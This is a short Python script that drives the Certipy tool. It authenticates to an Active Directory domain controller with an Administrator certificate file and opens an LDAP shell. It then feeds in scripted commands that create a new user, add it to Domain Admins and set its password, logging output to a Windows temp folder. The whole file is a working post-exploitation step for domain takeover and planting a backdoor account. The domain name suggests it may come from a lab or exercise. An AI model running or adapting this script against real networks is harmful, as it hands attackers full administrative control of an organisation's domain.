import io
import sys
import traceback

LOG = r'C:\Windows\Temp\certipy_ldap4.log'
logf = open(LOG, 'w', buffering=1, encoding='utf-8', errors='replace')
sys.stdout = logf
sys.stderr = logf
sys.stdin = io.StringIO(
    'add_user sq10da\n'
    'add_user_to_group sq10da "Domain Admins"\n'
    'change_password sq10da [redacted]\n'
    'exit\n'
)
sys.argv = ['certipy', 'auth', '-pfx', r'C:\Windows\Temp\admin500.pfx', '-password', '[redacted]',
            '-domain', 'ransommit.summit', '-username', 'Administrator',
            '-dc-ip', '192.168.140.40', '-ldap-shell']
try:
    from certipy.entry import main
    main()
except SystemExit:
    pass
except BaseException:
    traceback.print_exc()
finally:
    try:
        logf.flush()
    except Exception:
        pass
